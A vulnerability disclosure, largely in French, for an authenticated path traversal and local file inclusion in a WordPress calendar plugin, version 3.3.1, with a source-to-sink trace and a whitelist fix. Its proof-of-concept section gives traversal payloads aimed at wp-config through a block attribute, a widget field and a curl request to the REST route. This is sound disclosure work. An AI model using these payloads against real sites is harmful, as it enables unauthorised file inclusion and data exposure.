# Simple Google Calendar Outlook Events Widget 3.3.1 — Authenticated LFI / Path Traversal

**Researcher:** SPECTRA MZ (exploit4040)  
**Plugin:** Simple Google Calendar Outlook Events Widget  
**Slug:** `simple-google-icalendar-widget`  
**Affected version reviewed:** `3.3.1`  
**Classification:** CWE-22 / CWE-98  
**Preliminary severity:** Medium  
**Prerequisite:** Authenticated WordPress user with the capability required by the affected path

## Avis de sécurité

Une validation côté serveur insuffisante permet à la valeur contrôlable `sib_layout` d'atteindre `file_exists()` puis `require()` après concaténation avec l'extension `.php`. La valeur n'est pas limitée à une liste blanche et les séquences de traversal ne sont pas rejetées.

Cette page documente uniquement le comportement observé dans l'archive du plugin et une méthode de vérification sur une installation locale ou explicitement autorisée. Elle ne doit pas être utilisée contre un site tiers ou une installation de production sans autorisation.

## Exploitation / preuve de concept

### 1. Bloc Gutenberg

Un utilisateur authentifié autorisé à créer ou modifier un contenu contenant le bloc peut enregistrer un attribut de bloc similaire à celui-ci :

```json
{
  "blockName": "simplegoogleicalenderwidget/simple-ical-block",
  "attrs": {
    "wptype": "block",
    "sib_layout": "../../../../wp-config"
  }
}
```

Lors du rendu ou de l'aperçu, le plugin tente de construire un chemin similaire à :

```text
wp-content/themes/<active-theme>/templates/simple-google-calendar-widget/../../../../wp-config.php
```

Le chemin exact varie selon l'installation et l'ordre de recherche des répertoires. Cet exemple démontre le contrôle du chemin et la traversée de répertoires ; il ne revendique pas une exécution de code à distance automatique.

### 2. Widget classique

Sur une installation de test autorisée, un utilisateur autorisé à gérer les widgets peut saisir la valeur suivante dans le champ de mise en page du widget **Simple Google iCalendar Widget** :

```text
../../../../wp-config
```

La valeur est enregistrée puis réutilisée par le rendu du widget, où elle atteint `getLayoutPath()` puis `require()`.

### 3. Route REST

La route `set-sib-attrs` nécessite une session WordPress authentifiée et la capacité `edit_others_posts`. Exemple à utiliser uniquement sur un environnement de test autorisé, avec un nonce REST valide :

```bash
curl -X POST \
  "https://authorized-test-site.example/wp-json/simple-google-icalendar-widget/v1/set-sib-attrs" \
  -H "X-WP-Nonce: <valid-rest-nonce>" \
  --cookie "wordpress_logged_in_<hash>=<authenticated-session-cookie>" \
  --data-urlencode "sibid=poc-lfi-test" \
  --data-urlencode "sib_layout=../../../../wp-config"
```

Le contenu associé peut ensuite être demandé via :

```text
https://authorized-test-site.example/wp-json/simple-google-icalendar-widget/v1/content-by-ids?sibid=poc-lfi-test
```

Les domaines et identifiants de l'exemple sont volontairement fictifs. Aucun site tiers ne doit être ciblé.

## Source → sink

Les emplacements principaux observés dans la version `3.3.1` sont :

- `block.json:45-47` — `sib_layout` est déclaré comme une chaîne libre ;
- `includes/renderssv3.php:24-28` — les attributs du bloc sont transmis au rendu ;
- `includes/SimpleicalWidget.php:166-170` — la valeur du widget est convertie en chaîne sans liste blanche ;
- `includes/SimpleicalHelper.php:194-213` — la valeur atteint `require()` ;
- `includes/SimpleicalWidget.php:127-130` — le widget atteint également `require()` ;
- `includes/SimpleicalHelper.php:262-283` — construction du chemin et appel à `file_exists()`.

Schéma du flux :

```text
sib_layout contrôlable
        ↓
$layout . '.php'
        ↓
file_exists($dir . $template_name)
        ↓
getLayoutPath(...)
        ↓
require(...)
```

## Impact

Un utilisateur disposant des privilèges requis peut amener le plugin à inclure un fichier PHP existant en dehors du répertoire de modèles prévu. L'impact final dépend des fichiers présents sur le serveur et de leur comportement lors de l'inclusion. Une RCE automatique n'est pas revendiquée par cette PoC.

## Correctif recommandé

Utiliser une liste blanche côté serveur, avant toute résolution de chemin ou inclusion :

```php
private static function allowed_layouts(): array {
    return [
        'default',
        'old-style',
        'start-with-summary',
        'startdate-higher-level',
        'rest_ph/rest_client_placeholder',
    ];
}

private static function normalize_layout($layout): string {
    $layout = (string) $layout;

    if (!in_array($layout, self::allowed_layouts(), true)) {
        return 'default';
    }

    if (strpos($layout, '..') !== false ||
        strpos($layout, '/') !== false ||
        strpos($layout, '\\') !== false ||
        strpos($layout, "\0") !== false) {
        return 'default';
    }

    return $layout;
}
```

Le correctif doit être appliqué aux chemins de rendu du bloc, du widget classique et de la persistance/rendu REST. La solution la plus sûre consiste à associer chaque nom de mise en page autorisé à un chemin absolu fixe, puis à vérifier avec `realpath()` que le fichier final reste sous un répertoire approuvé.

## Références

- Plugin WordPress : https://wordpress.org/plugins/simple-google-icalendar-widget/
- Dépôt officiel : https://github.com/bramwaas/wordpress-plugin-wsa-simple-google-icalendar-widget
- Rapporteur : https://exploit4040.github.io/MZ

**Responsible disclosure:** testez uniquement sur une installation que vous possédez ou pour laquelle vous disposez d'une autorisation explicite.
